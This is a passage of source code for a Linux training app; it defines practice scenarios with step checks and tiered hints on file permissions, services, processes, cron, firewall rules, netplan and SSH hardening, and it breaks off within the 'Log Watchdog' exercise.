/* Linux Lab © 2026 Jonathan Philip Mayo. All rights reserved. */
// Practice scenarios: 20 hands-on problems listed from easy to difficult, in four levels of five.
// Each scenario is a story plus a list of STAGES. A stage has a live checklist entry (`text`), a check, and three
// progressive hints: 1 = a nudge, 2 = the tool to use, 3 = the exact command. The app shows the hints of the first
// stage that is not solved yet. English lives here; the other languages live in i18n-practice-*.js (same order).
//
// To add a scenario: append sc(...) to PRACTICE below (unique id), add its tier, then add the translations.

import { TICKETS } from './tickets.js?v=20270101053915';

const root = { o: 'root', g: 'root' };
const home = u => '/home/' + u;
const exe = (v, p) => ((+(v.node(p)?.m[0] ?? 0)) & 1) === 1;
// All file names below a folder (recursive), so a check can look at a whole tree.
const tree = (v, p) => { const n = v.node(p); if (!n) return []; if (n.t === 'f') return [p]; return Object.keys(n.c).flatMap(k => tree(v, p.replace(/\/$/, '') + '/' + k)); };
// True when a command matching `later` was typed after a command matching `first` (so the learner verified the fix).
// Every node (folders and files) at and below a path, for checks that must cover a whole tree.
const walk = (v, p) => { const n = v.node(p); return n ? [n, ...(n.t === 'd' ? Object.keys(n.c).flatMap(k => walk(v, p.replace(/\/$/, '') + '/' + k)) : [])] : []; };
const after = (v, first, later) => { const h = v.history, i = h.findIndex(c => first.test(c)); return i >= 0 && h.slice(i + 1).some(c => later.test(c)); };

const sc = (id, tier, title, body, stages, setup) => ({
  id, tier, practice: true, title, body, setup,
  tasks: stages.map(s => ({ text: s.text, check: s.check })),
  stageHints: stages.map(s => s.hints),
  check: v => stages.every(s => s.check(v)),
});

export const PRACTICE = [
  // ---------------------------------------------------------------- Level 1: Beginner
  sc('pr-lost-found', 1, 'Lost and Found',
    'Priya from finance saved the budget notes somewhere inside your `documents` folder last week, and the meeting starts in five minutes. She does not remember the folder, only the file name: `budget-notes.txt`. Find the file, read it, and keep a copy where you can reach it quickly.',
    [
      { text: 'Search `~/documents` for the file `budget-notes.txt`.',
        hints: ['You do not have to open the folders one by one. Linux can search a whole folder tree for you.', 'The `find` command takes a starting folder and `-name` followed by the file name.', '`find ~/documents -name budget-notes.txt`'],
        check: v => v.ran(/^find\s.*budget-notes/) },
      { text: 'Read the file on the screen.',
        hints: ['Printing a text file on the screen is one of the simplest jobs in the shell.', 'Use `cat` followed by the full path that the search showed you.', '`cat ~/documents/2026/q3/budget-notes.txt`'],
        check: v => v.ran(/^(cat|head|tail)\s.*budget-notes\.txt/) },
      { text: 'Copy the file into `~/archive`. The original must stay where it is.',
        hints: ['You want a second copy, not to carry the original away.', '`cp` needs a source and a destination: `cp SOURCE DESTINATION`.', '`cp ~/documents/2026/q3/budget-notes.txt ~/archive/`'],
        check: v => /laptops/.test(v.read('~/archive/budget-notes.txt') ?? '') && !!v.node('~/documents/2026/q3/budget-notes.txt') },
    ],
    ({ put, user }) => {
      const d = home(user) + '/documents';
      put(d + '/2025/old-budget.txt', 'Budget 2025 (closed)\n');
      put(d + '/2026/q1/summary.txt', 'Q1 summary\n');
      put(d + '/2026/q3/travel.txt', 'Train tickets for the Berlin trip\n');
      put(d + '/2026/q3/budget-notes.txt', 'Budget meeting notes\nApprove the new laptops.\nCut travel by 10 percent.\n');
      put(d + '/misc/ideas.txt', 'Ideas for the team day\n');
    }),

  sc('pr-script-wont-run', 1, 'The Script That Will Not Run',
    'Marcus wrote the script `~/scripts/report.sh` to print the weekly numbers, but the shell refuses to start it. He also keeps a file with passwords in the same folder, and everybody on the machine can read it. Fix both problems.',
    [
      { text: 'Try to run `~/scripts/report.sh` and read the error message.',
        hints: ['Start by reproducing the problem and reading exactly what the system says.', 'A script is started by typing its path. Use the full path or go into the folder and use `./`.', '`~/scripts/report.sh`'],
        check: v => v.history.some(c => /^(\.\/|~\/|\/)\S*report\.sh\s*$/.test(c)) },
      { text: 'Make the script executable for its owner, then run it again. It must print the report.',
        hints: ['The error means the file is not marked as a program yet.', '`chmod` changes permissions, and `u+x` adds the execute permission for the owner. Then run the script again.', '`chmod u+x ~/scripts/report.sh` and then `~/scripts/report.sh`'],
        check: v => exe(v, '~/scripts/report.sh') && after(v, /^chmod\s.*report\.sh/, /^(\.\/|~\/|\/)\S*report\.sh\s*$/) },
      { text: 'Make `~/scripts/credentials.txt` private: only the owner may read and write it (mode 600).',
        hints: ['A password file should not be readable by other people.', 'Numeric modes use three digits for owner, group and others. Read is 4 and write is 2.', '`chmod 600 ~/scripts/credentials.txt`'],
        check: v => v.node('~/scripts/credentials.txt')?.m === '600' },
    ],
    ({ write, user }) => {
      write(home(user) + '/scripts/report.sh', 'echo Weekly report: 42 orders, 3 returns\n');
      write(home(user) + '/scripts/credentials.txt', 'admin:Summer2026!\n');
    }),

  sc('pr-sleeping-web', 1, 'The Sleeping Web Server',
    'The shop website has been unreachable since last night\'s maintenance reboot. Nobody knows whether the web server crashed or was simply never started again. Bring the site back, and make sure it also returns after the next reboot.',
    [
      { text: 'Check the state of the web server (nginx).',
        hints: ['Before you change anything, ask the system what state the service is in.', 'Services are inspected with `systemctl status NAME`. Read the line that starts with Active.', '`systemctl status nginx`'],
        check: v => v.ran(/^(sudo\s+)?systemctl\s+(status|is-active)\s+nginx/) },
      { text: 'Start nginx.',
        hints: ['The service is stopped, so it has to be started.', '`systemctl start NAME` changes the running state. Changing services needs `sudo`.', '`sudo systemctl start nginx`'],
        check: v => v.sys.svc.nginx },
      { text: 'Make nginx start automatically at boot.',
        hints: ['Running right now and running after a reboot are two different settings.', '`systemctl enable NAME` turns on start at boot.', '`sudo systemctl enable nginx`'],
        check: v => v.sys.enabled.nginx },
      { text: 'Prove that the site answers: fetch it with `curl`.',
        hints: ['A fix is only a fix once you have tested it from the visitor\'s side.', '`curl` fetches a web page. The server is this machine, so the host name is `localhost`.', '`curl localhost`'],
        check: v => v.sys.svc.nginx && v.ran(/^curl\s.*localhost/) },
    ],
    ({ sys }) => { sys.svc.nginx = false; sys.enabled.nginx = false; }),

  sc('pr-runaway', 1, 'Runaway Process',
    'The server has become sluggish and visitors say pages take ten seconds to load. Something is eating the processor. Find it and stop it, but do not touch the other programs: the mail synchronizer must keep running.',
    [
      { text: 'Find out which process uses the most CPU.',
        hints: ['Linux can show a live ranking of what the machine is busy with.', '`top` sorts by CPU, and `ps aux` lists every process. Look for the big number in the CPU column.', '`top` (or `ps aux`)'],
        check: v => v.ran(/^(top|ps)\b/) },
      { text: 'Stop the process that uses about 90 percent of the CPU and leave all others running.',
        hints: ['Every process has a number, its PID. You need the PID of the culprit.', '`kill PID` asks a process to quit. `pkill NAME` does the same by name.', '`kill 4821`'],
        check: v => !v.sys.extra.some(p => p.pid === 4821) && v.sys.extra.some(p => p.pid === 4822) && v.sys.extra.some(p => p.pid === 3100) },
      { text: 'Check that the load has dropped.',
        hints: ['After a fix, look at the same numbers that showed the problem.', '`uptime` shows the load average in one line, and `top` shows the ranking again.', '`uptime`'],
        check: v => !v.sys.extra.some(p => p.pid === 4821) && after(v, /^(sudo\s+)?(p?kill)\b/, /^(uptime|top|ps)\b/) },
    ],
    ({ sys, user }) => {
      sys.extra.push({ pid: 4821, user, cpu: 92.5, mem: 12.0, cmd: '/usr/bin/video-encoder --batch' }, { pid: 4822, user, cpu: 1.2, mem: 0.8, cmd: '/usr/bin/mail-sync' });
    }),

  sc('pr-spring-cleaning', 1, 'Spring Cleaning',
    'The `downloads` folder is a mess. A crashed installer left temporary files behind, and three invoices are mixed up with everything else. Delete the temporary files, sort the invoices into their own folder, and do not lose the readme.',
    [
      { text: 'Look at what is in `~/downloads`.',
        hints: ['Always look before you delete anything.', '`ls` lists a folder. Give it the path of the folder.', '`ls ~/downloads`'],
        check: v => v.ran(/^ls\b.*downloads/) || (v.ran(/^cd\s.*downloads/) && v.ran(/^ls\b/)) },
      { text: 'Delete all the temporary files (the ones that end in `.tmp`) and nothing else.',
        hints: ['A wildcard lets one command match many files at once.', '`rm` deletes files, and `*.tmp` matches every name that ends in `.tmp`.', '`rm ~/downloads/*.tmp`'],
        check: v => { const f = tree(v, '~/downloads'); return !f.some(p => /\.tmp$/.test(p)) && f.some(p => p.endsWith('/readme.txt')) && f.filter(p => /invoice-00[123]\.txt$/.test(p)).length === 3; } },
      { text: 'Create the folder `~/downloads/invoices` and move the three invoice files into it.',
        hints: ['First make the new folder, then move the files into it.', '`mkdir` makes a folder, and `mv` moves files. The wildcard `invoice-*` matches all three invoices.', '`mkdir ~/downloads/invoices` and then `mv ~/downloads/invoice-*.txt ~/downloads/invoices/`'],
        check: v => { const d = v.node('~/downloads/invoices'), top = v.node('~/downloads'); return d?.t === 'd' && ['001', '002', '003'].every(n => d.c[`invoice-${n}.txt`]) && !Object.keys(top.c).some(k => /^invoice-/.test(k)) && !!top.c['readme.txt']; } },
    ],
    ({ put, user }) => {
      const d = home(user) + '/downloads';
      for (const f of ['setup1.tmp', 'setup2.tmp', 'cache.tmp']) put(d + '/' + f, 'temporary data\n');
      for (const n of ['001', '002', '003']) put(d + `/invoice-${n}.txt`, `Invoice ${n}: paid\n`);
      put(d + '/readme.txt', 'Keep this file.\n');
    }),

  // ---------------------------------------------------------------- Level 2: Intermediate
  sc('pr-nightly-backup', 2, 'The Nightly Backup',
    'The backup script is supposed to run every night at 02:30, but last week\'s backup is missing. Someone started to set up the schedule and left a broken line behind, and the script itself was never marked as executable. Repair the schedule.',
    [
      { text: 'Look at the current schedule of your user.',
        hints: ['First find out what is scheduled right now.', '`crontab -l` lists the scheduled jobs. A valid line has five time fields before the command.', '`crontab -l`'],
        check: v => v.ran(/^crontab\s+-l/) },
      { text: 'Make `~/scripts/backup.sh` executable.',
        hints: ['The scheduler can only start a program that is allowed to run.', '`chmod +x FILE` adds the execute permission.', '`chmod +x ~/scripts/backup.sh`'],
        check: v => exe(v, '~/scripts/backup.sh') },
      { text: 'Replace the broken line with a valid entry that runs the script every night at 02:30. Use the full path of the script.',
        hints: ['A schedule line has five time fields (minute, hour, day of month, month, day of week) followed by the command. The scheduler does not understand `~`, so write the full path.', 'Write the line with `echo` and load it with `crontab -`, which reads the new schedule from the pipe. The variable `$HOME` holds the full path of your home folder.', '`echo "30 2 * * * $HOME/scripts/backup.sh" | crontab -`'],
        check: v => new RegExp('^30 2 \\* \\* \\* ' + v.home + '/scripts/backup\\.sh\\s*$', 'm').test(v.sys.cron) && !/^30 2 \* \* backup/m.test(v.sys.cron) },
    ],
    ({ sys }) => { sys.cron = '# nightly backup\n30 2 * * backup.sh\n'; }),

  sc('pr-new-teammate', 2, 'Meet the New Teammate',
    'Jordan joins the design team on Monday and needs an account. The designers share the folder `/srv/designs`, but it belongs to root and nobody on the team can write to it. Set everything up so that Jordan can start working on the first day.',
    [
      { text: 'Create the group `designers`.',
        hints: ['Teams are represented by groups, so the group comes first.', '`groupadd NAME` creates a group. Account changes need `sudo`.', '`sudo groupadd designers`'],
        check: v => !!v.acct.groups.designers },
      { text: 'Create the user `jordan` with a home folder and add this user to the group `designers`.',
        hints: ['There are two jobs: create the account, then put it into the group. Jordan needs a home folder.', '`useradd -m NAME` creates a user with a home folder, and `usermod -aG GROUP NAME` appends the user to a group.', '`sudo useradd -m jordan` and then `sudo usermod -aG designers jordan`'],
        check: v => !!v.acct.users.jordan && !!v.node('/home/jordan') && !!v.acct.groups.designers?.members.includes('jordan') },
      { text: 'Make the group `designers` the owning group of `/srv/designs` and of everything inside it.',
        hints: ['Every file and folder has an owning user and an owning group. The group is what you have to change.', '`chgrp GROUP PATH` changes the owning group, and `-R` includes everything inside a folder.', '`sudo chgrp -R designers /srv/designs`'],
        check: v => v.node('/srv/designs')?.g === 'designers' && v.node('/srv/designs/logo.txt')?.g === 'designers' },
      { text: 'Let the group read, write and enter the folder, and keep everyone else out (mode 770 for `/srv/designs`).',
        hints: ['To work in a folder, group members need read, write and execute permission. Other people need nothing.', 'A numeric mode has three digits for owner, group and others. Use `chmod` with 7 for the owner, 7 for the group and 0 for the others.', '`sudo chmod 770 /srv/designs`'],
        check: v => v.node('/srv/designs')?.m === '770' },
    ],
    ({ put }) => {
      put('/srv/designs', null, { m: '755', ...root });
      put('/srv/designs/logo.txt', 'logo version 1\n', { m: '644', ...root });
    }),

  sc('pr-needle-log', 2, 'Needle in the Log',
    'The order system has been misbehaving. Your manager needs a few facts for the meeting, and the log `/var/log/shop/orders.log` has the answers. Do not read it line by line: let the shell filter it, and save each answer in a file in your home folder.',
    [
      { text: 'Count the lines that contain `ERROR` and save the number in `~/error-count.txt`.',
        hints: ['Searching a file for a word and counting the matches are jobs for the same command.', '`grep -c WORD FILE` prints how many lines contain the word. Use `>` to save the output in a file.', '`grep -c ERROR /var/log/shop/orders.log > ~/error-count.txt`'],
        check: v => (v.read('~/error-count.txt') ?? '').trim() === '5' },
      { text: 'Save the names of the users who had errors in `~/error-users.txt`: each name once, sorted alphabetically, without the text `user=`.',
        hints: ['You need only the ERROR lines, then only one column of them, and then every name only once.', 'Chain commands with `|`: `grep` keeps the error lines, `cut` picks a column, `sort` and `uniq` sort and remove duplicates. Fields are separated by spaces, and the user is field 5. A second `cut -d = -f 2` removes the text before the equals sign.', '`grep ERROR /var/log/shop/orders.log | cut -d \' \' -f 5 | cut -d = -f 2 | sort | uniq > ~/error-users.txt`'],
        check: v => JSON.stringify((v.read('~/error-users.txt') ?? '').trim().split('\n').map(x => x.replace(/^user=/, '').trim())) === '["lena","mara","sam"]' },
      { text: 'Save the last ERROR line of the log in `~/last-error.txt`.',
        hints: ['The most recent event is at the end of the file.', 'Filter with `grep`, then let `tail -n 1` keep only the last line.', '`grep ERROR /var/log/shop/orders.log | tail -n 1 > ~/last-error.txt`'],
        check: v => (v.read('~/last-error.txt') ?? '').trim() === '2026-12-12 09:10:40 ERROR order=1011 user=sam code=E42' },
      { text: 'Find the most frequent error code and save that line (the count may be included) in `~/top-code.txt`.',
        hints: ['Count how often each code appears, then look at the biggest number.', '`sort` puts equal lines next to each other, `uniq -c` counts them, `sort -rn` puts the biggest count first, and `head -n 1` keeps the top line.', '`grep ERROR /var/log/shop/orders.log | cut -d \' \' -f 6 | sort | uniq -c | sort -rn | head -n 1 > ~/top-code.txt`'],
        check: v => { const t = v.read('~/top-code.txt') ?? ''; return /E42/.test(t) && !/E17|E99/.test(t); } },
    ],
    ({ write }) => {
      write('/var/log/shop/orders.log', [
        '2026-12-12 08:01:10 INFO order=1001 user=mara total=40', '2026-12-12 08:03:22 ERROR order=1002 user=sam code=E42', '2026-12-12 08:07:45 INFO order=1003 user=lena total=15',
        '2026-12-12 08:12:03 ERROR order=1004 user=mara code=E17', '2026-12-12 08:15:30 INFO order=1005 user=sam total=70', '2026-12-12 08:21:11 WARN order=1006 user=lena slow=3s',
        '2026-12-12 08:30:02 ERROR order=1007 user=sam code=E42', '2026-12-12 08:41:19 INFO order=1008 user=omar total=22', '2026-12-12 08:55:48 ERROR order=1009 user=lena code=E99',
        '2026-12-12 09:02:05 INFO order=1010 user=mara total=31', '2026-12-12 09:10:40 ERROR order=1011 user=sam code=E42', '2026-12-12 09:20:33 INFO order=1012 user=omar total=18',
      ].join('\n') + '\n');
    }),

  sc('pr-office-ssh', 2, 'Office-Only SSH',
    'Security noticed that SSH is open to the whole internet. Only the office network `192.168.1.0/24` may log in remotely, while the website on port 80 must stay public. Change the firewall rules without locking anybody out: add the new rule first, and only then remove the old one.',
    [
      { text: 'Show the current firewall rules.',
        hints: ['You cannot change rules safely before you know which ones exist.', '`ufw status` lists the rules. Adding the word `numbered` puts a number in front of each rule.', '`sudo ufw status numbered`'],
        check: v => v.ran(/^(sudo\s+)?ufw\s+status/) },
      { text: 'Add a rule that allows port 22 only from the network `192.168.1.0/24`.',
        hints: ['Firewall rules can be limited to a source network.', 'The pattern is `ufw allow from NETWORK to any port PORT`.', '`sudo ufw allow from 192.168.1.0/24 to any port 22`'],
        check: v => v.sys.fwFrom.includes('22/tcp from 192.168.1.0/24') },
      { text: 'Remove the old rule that allows port 22 from everywhere. Port 80 must stay open.',
        hints: ['Deleting a rule uses the same words as creating it, with one more word in front.', '`ufw delete allow PORT/tcp` removes the matching rule.', '`sudo ufw delete allow 22/tcp`'],
        check: v => v.sys.fwFrom.includes('22/tcp from 192.168.1.0/24') && !v.sys.fw.includes('22/tcp') && v.sys.fw.includes('80/tcp') },
      { text: 'Check the final result.',
        hints: ['End every change with a look at the final state.', '`ufw status` shows all rules. You should see port 80 and the office rule only.', '`sudo ufw status`'],
        check: v => after(v, /^(sudo\s+)?ufw\s+delete/, /^(sudo\s+)?ufw\s+status/) },
    ],
    () => {}),

  sc('pr-port-conflict', 2, 'Port Conflict',
    'After a deployment nginx refuses to start and the website is down. Another program is already using port 80: a test server that somebody started by hand and forgot. Find it, remove it, and bring the real web server back.',
    [
      { text: 'Try to start nginx and read the error message.',
        hints: ['Reproduce the failure first. The error message is your first clue.', 'Start the service with `systemctl start`, and look at the message it prints.', '`sudo systemctl start nginx`'],
        check: v => v.ran(/^(sudo\s+)?systemctl\s+(start|restart)\s+nginx/) },
      { text: 'Find out which program is listening on port 80.',
        hints: ['Two programs cannot use the same port. Find out who is already using it.', '`ss -tuln` lists all listening ports, and the line for port 80 also shows the program and its PID.', '`sudo ss -tuln`'],
        check: v => v.ran(/^(sudo\s+)?ss\s/) },
      { text: 'Stop the stray test server. It belongs to root.',
        hints: ['Now that you know who it is, you can remove it.', '`kill PID` stops a process. A process that belongs to root needs `sudo`.', '`sudo kill 5100`'],
        check: v => !v.sys.extra.some(p => p.pid === 5100) },
      { text: 'Start nginx again and prove that the website answers.',
        hints: ['The port is free now, so the original problem should be gone.', 'Start the service again, then fetch the page with `curl`.', '`sudo systemctl start nginx` and then `curl localhost`'],
        check: v => v.sys.svc.nginx && v.ran(/^curl\s.*localhost/) },
    ],
    ({ sys }) => {
      sys.svc.nginx = false;
      sys.extra.push({ pid: 5100, user: 'root', cpu: 0.5, mem: 1.0, cmd: 'python3 -m http.server 80', port: 80 });
    }),

  // ---------------------------------------------------------------- Level 3: Advanced
  sc('pr-team-folder', 3, 'The Team Folder',
    'Alice and Bob start project Alpha today. All their files go into `/srv/projects/alpha`, which is owned by root, so nobody can save anything there. Build a proper team setup: a shared group, the right ownership and the right permissions. Nobody outside the team may see the files.',
    [
      { text: 'Create the group `alpha` and add the users `alice` and `bob` to it.',
        hints: ['A team is a group. The group comes first, then the members.', '`groupadd` creates a group and `usermod -aG GROUP USER` adds a user to it. You need `sudo` for both, and one `usermod` per person.', '`sudo groupadd alpha` and then `sudo usermod -aG alpha alice` and `sudo usermod -aG alpha bob`'],
        check: v => { const g = v.acct.groups.alpha; return !!g && g.members.includes('alice') && g.members.includes('bob'); } },
      { text: 'Make `alpha` the owning group of `/srv/projects/alpha` and of everything inside it, including the subfolders.',
        hints: ['The files must belong to the group, not only the top folder.', '`chgrp GROUP PATH` changes the group, and `-R` goes through all subfolders.', '`sudo chgrp -R alpha /srv/projects/alpha`'],
        check: v => walk(v, '/srv/projects/alpha').length > 3 && walk(v, '/srv/projects/alpha').every(n => n.g === 'alpha') },
      { text: 'Let the group read and write everything in the folder and let other people in nowhere (mode 770 for all of it).',
        hints: ['Owner and group need read, write and execute (7). Other people need nothing (0).', 'Use `chmod -R` with a three digit mode so that the subfolders and the files inside are changed as well.', '`sudo chmod -R 770 /srv/projects/alpha`'],
        check: v => walk(v, '/srv/projects/alpha').every(n => n.m[2] === '0' && +n.m[1] >= 6) && walk(v, '/srv/projects/alpha').length > 3 },
      { text: 'Look at the result with a long listing to prove that the owner, the group and the modes are right.',
        hints: ['End with a check. A long listing shows owners, groups and permissions.', '`ls -l` prints the long format. Give it the folder.', '`ls -l /srv/projects/alpha`'],
        check: v => after(v, /^(sudo\s+)?chmod\s/, /^(sudo\s+)?ls\s+-\w*l\w*\s.*alpha/) },
    ],
    ({ put }) => {
      put('/srv/projects', null, { m: '755', ...root });
      put('/srv/projects/alpha', null, { m: '755', ...root });
      put('/srv/projects/alpha/plan.txt', 'Project Alpha: kickoff plan\n', { m: '644', ...root });
      put('/srv/projects/alpha/specs', null, { m: '755', ...root });
      put('/srv/projects/alpha/specs/design.txt', 'Design notes\n', { m: '644', ...root });
    }),

  sc('pr-stubborn-process', 3, 'The Stubborn Process',
    'The server crawls. A data job called `data-crunch` has gone wild and eats almost all of the CPU, and a normal `kill` does not seem to impress it. A second program, `report-builder`, is also busy but it is doing real work for the finance team and must survive. Remove only the guilty process, and check that the machine recovers.',
    [
      { text: 'Find the process that uses the most CPU.',
        hints: ['Look at the running processes and sort your eyes by the CPU column.', '`top` shows the busiest processes first, and `ps aux` lists them all.', '`top` or `ps aux`'],
        check: v => v.ran(/^(top|ps)\b/) },
      { text: 'Ask the process politely to stop with a plain `kill` and its PID (6200).',
        hints: ['The first attempt is always the polite one. Use the number from the PID column.', '`kill PID` sends the normal stop request (SIGTERM). Try it on the PID of `data-crunch`.', '`kill 6200`'],
        check: v => v.history.some(c => /^kill\s+6200\s*$/.test(c)) },
      { text: 'Check whether the process is still running.',
        hints: ['Never assume that a kill worked. Look again.', 'List the processes again and look for the name or the PID. `pgrep` can search by name.', '`ps aux | grep data-crunch`'],
        check: v => after(v, /^kill\s+6200\s*$/, /^(ps|top|pgrep)\b/) },
      { text: 'It ignores the polite request. Force it to stop with signal 9, and leave `report-builder` alone.',
        hints: ['Some programs ignore the polite request. Linux has a signal that cannot be ignored.', '`kill -9 PID` sends SIGKILL, which the kernel carries out without asking the program.', '`kill -9 6200`'],
        check: v => !v.sys.extra.some(p => p.pid === 6200) && v.sys.extra.some(p => p.pid === 6201) },
      { text: 'Confirm that the load on the machine went down.',
        hints: ['Prove that the fix worked.', '`uptime` shows the load average, and `top` shows the busiest processes again.', '`uptime`'],
        check: v => after(v, /^kill\s+-9\s+6200/, /^(uptime|top)\b/) },
    ],
    ({ sys, user }) => {
      sys.extra.push({ pid: 6200, user, cpu: 94.0, mem: 18.5, cmd: '/opt/jobs/data-crunch --threads 16', stubborn: true }, { pid: 6201, user, cpu: 41.0, mem: 6.2, cmd: '/opt/jobs/report-builder --finance' });
    }),

  sc('pr-netplan-typo', 3, 'The Netplan Typo',
    'After a late-night edit, the server lost its internet connection: it cannot reach the outside world and it cannot resolve names. The network is configured in `/etc/netplan/01-net.yaml`, and somebody typed wrong values for the gateway and for the DNS server. The correct address of the router is `192.168.1.1`, and it also answers DNS questions.',
    [
      { text: 'Reproduce the problem: ping `example.com` and read the error.',
        hints: ['See the failure with your own eyes before you change anything.', '`ping` sends a test packet. Add `-c 2` to send only two.', '`ping -c 2 example.com`'],
        check: v => v.ran(/^ping\b/) },
      { text: 'Read the network configuration file.',
        hints: ['The settings live in a text file under `/etc/netplan`.', 'Print the file with `cat` and look at the `gateway4` line and at the `nameservers` section.', '`cat /etc/netplan/01-net.yaml`'],
        check: v => v.ran(/^(sudo\s+)?cat\s.*01-net\.yaml/) },
      { text: 'Correct the gateway: it must be `192.168.1.1`.',
        hints: ['One wrong number in one line. You can replace the text without opening an editor.', '`sed -i \'s/OLD/NEW/\' FILE` replaces text inside a file. The file belongs to root, so you need `sudo`.', '`sudo sed -i \'s/192.168.1.254/192.168.1.1/\' /etc/netplan/01-net.yaml`'],
        check: v => /gateway4:\s*192\.168\.1\.1\s*$/m.test(v.read('/etc/netplan/01-net.yaml') ?? '') },
      { text: 'Correct the DNS server in the `nameservers` section: it must be `192.168.1.1` as well.',
        hints: ['The DNS server address has one digit too many.', 'Use the same `sed -i` idea again. The wrong value in the file is `192.168.1.11`.', '`sudo sed -i \'s/192.168.1.11/192.168.1.1/\' /etc/netplan/01-net.yaml`'],
        check: v => /nameservers:\s*\n\s*addresses:\s*\[192\.168\.1\.1\]/.test(v.read('/etc/netplan/01-net.yaml') ?? '') },
      { text: 'Apply the new network configuration.',
        hints: ['Editing the file changes nothing until the system reads it again.', '`netplan apply` loads the configuration, and it needs root rights.', '`sudo netplan apply`'],
        check: v => v.sys.route && /nameserver 192\.168\.1\.1/.test(v.read('/etc/resolv.conf') ?? '') },
      { text: 'Prove that the connection works again: ping `example.com`.',
        hints: ['Repeat the test that failed at the beginning.', 'The same `ping` command as before should work now.', '`ping -c 2 example.com`'],
        check: v => after(v, /^(sudo\s+)?netplan\s+apply/, /^ping\b.*example\.com/) },
    ],
    ({ sys, put, write }) => {
      sys.route = false;
      put('/etc/netplan/01-net.yaml', 'network:\n  version: 2\n  ethernets:\n    eth0:\n      addresses: [192.168.1.50/24]\n      gateway4: 192.168.1.254\n      nameservers:\n        addresses: [192.168.1.11]\n', { m: '644', ...root });
      write('/etc/resolv.conf', 'nameserver 192.168.1.11\n');
    }),

  sc('pr-lock-front-door', 3, 'Lock the Front Door',
    'A security audit complains about the SSH server: the root account may log in directly, passwords are accepted (so attackers can guess them) and X11 forwarding is on although nobody needs it. Harden `/etc/ssh/sshd_config`, but work like a professional: keep a backup first and activate and verify the change at the end.',
    [
      { text: 'Make a backup copy of the configuration as `/etc/ssh/sshd_config.bak` before you change anything.',
        hints: ['Professionals never edit an important file without a way back.', '`cp SOURCE DESTINATION` copies a file. The folder belongs to root, so use `sudo`.', '`sudo cp /etc/ssh/sshd_config /etc/ssh/sshd_config.bak`'],
        check: v => /PermitRootLogin yes/.test(v.read('/etc/ssh/sshd_config.bak') ?? '') },
      { text: 'Forbid direct root logins: set `PermitRootLogin no`.',
        hints: ['The setting is one line in the file, and it now says `yes`.', '`sed -i \'s/OLD/NEW/\' FILE` replaces text in place. Use `sudo`.', '`sudo sed -i \'s/PermitRootLogin yes/PermitRootLogin no/\' /etc/ssh/sshd_config`'],
        check: v => /^PermitRootLogin no$/m.test(v.read('/etc/ssh/sshd_config') ?? '') },
      { text: 'Turn off password logins (`PasswordAuthentication no`) and X11 forwarding (`X11Forwarding no`).',
        hints: ['Two more lines to change. People will have to log in with their keys.', 'Run the same `sed -i` idea once for each setting.', '`sudo sed -i \'s/PasswordAuthentication yes/PasswordAuthentication no/\' /etc/ssh/sshd_config` and `sudo sed -i \'s/X11Forwarding yes/X11Forwarding no/\' /etc/ssh/sshd_config`'],
        check: v => { const t = v.read('/etc/ssh/sshd_config') ?? ''; return /^PasswordAuthentication no$/m.test(t) && /^X11Forwarding no$/m.test(t); } },
      { text: 'Restart the SSH service so that it loads the new settings.',
        hints: ['A running service reads its configuration only when it starts.', '`systemctl restart NAME` stops and starts a service. The name of the SSH service is `ssh`.', '`sudo systemctl restart ssh`'],
        check: v => { const t = v.sys.sshdLoaded; return /^PermitRootLogin no$/m.test(t) && /^PasswordAuthentication no$/m.test(t) && /^X11Forwarding no$/m.test(t); } },
      { text: 'Verify that the SSH service is running again.',
        hints: ['A broken configuration can stop the service. Always look afterwards.', '`systemctl status NAME` shows whether the service is active.', '`sudo systemctl status ssh`'],
        check: v => v.sys.svc.ssh && after(v, /^(sudo\s+)?systemctl\s+restart\s+ssh/, /^(sudo\s+)?systemctl\s+(status|is-active)\s+ssh/) },
    ],
    () => {}),

  sc('pr-fresh-server', 3, 'Fresh Server Checklist',
    'A new web server was installed this morning. Your checklist: it needs two extra programs (`fail2ban` to block attackers and `htop` to watch the machine), the web server `nginx` is installed but off and must also start by itself after a reboot, and the firewall must allow secure web traffic on port 443.',
    [
      { text: 'Refresh the list of available packages.',
        hints: ['A fresh system does not know yet which packages exist in the repositories.', '`apt update` downloads the package lists. Installing software needs root.', '`sudo apt update`'],
        check: v => v.sys.apt.updated },
      { text: 'Install `fail2ban` and `htop`.',
        hints: ['Two programs, one command.', '`apt install` accepts several package names in a row.', '`sudo apt install fail2ban htop`'],
        check: v => v.sys.apt.installed.includes('fail2ban') && v.sys.apt.installed.includes('htop') },
      { text: 'Start `nginx` now and enable it so that it starts at boot.',
        hints: ['Two different things: running now, and running after the next reboot.', '`systemctl start NAME` runs a service now, and `systemctl enable NAME` makes it start at boot.', '`sudo systemctl start nginx` and then `sudo systemctl enable nginx`'],
        check: v => v.sys.svc.nginx && v.sys.enabled.nginx },
      { text: 'Allow port 443 (HTTPS) through the firewall.',
        hints: ['The firewall blocks everything that is not allowed explicitly.', '`ufw allow` takes a port and a protocol like `443/tcp`.', '`sudo ufw allow 443/tcp`'],
        check: v => v.sys.fw.includes('443/tcp') },
      { text: 'Verify your work: look at the firewall rules and make sure that the web server answers.',
        hints: ['Check both results with two commands.', '`ufw status` shows the rules, and `curl localhost` fetches the page from the local web server.', '`sudo ufw status` and then `curl localhost`'],
        check: v => after(v, /^(sudo\s+)?ufw\s+allow/, /^(sudo\s+)?ufw\s+status/) && v.ran(/^curl\s.*localhost/) },
    ],
    ({ sys }) => { sys.svc.nginx = false; sys.enabled.nginx = false; }),

  // ---------------------------------------------------------------- Level 4: Expert
  sc('pr-log-watchdog', 4, 'The Log Watchdog',
    'The application writes its messages to `/var/log/app/app.log`, and nobody notices when errors pile up. Build a small watchdog tool: a script that gets a log file as its argument, counts the lines with `ERROR`, and reports the problem with an exit status that other programs can test. Then let the system run it every 15 minutes.',
    [
      { text: 'Create the script `~/bin/watchdog.sh`. It takes the log file as the first argument, counts the `ERROR` lines, and if there are any it prints `N errors found in FILE` and exits with status 1. Otherwise it prints `clean`.',
        hints: ['Think about the steps first: count the matching lines, compare the number with 0, print and leave with an exit status.', 'In a script the first argument is `$1`. `$(command)` stores the output of a command in a variable, `[ "$n" -gt 0 ]` compares numbers inside an `if`, and `exit 1` ends the script with a failure status. `echo -e` lets one `echo` write several lines with `\\n`.', '`echo -e \'n=$(grep -c ERROR "$1")\\nif [ "$n" -gt 0 ]; then\\n  echo "$n errors found in $1"\\n  exit 1\\nfi\\necho clean\' > ~/bin/watchdog.sh`'],
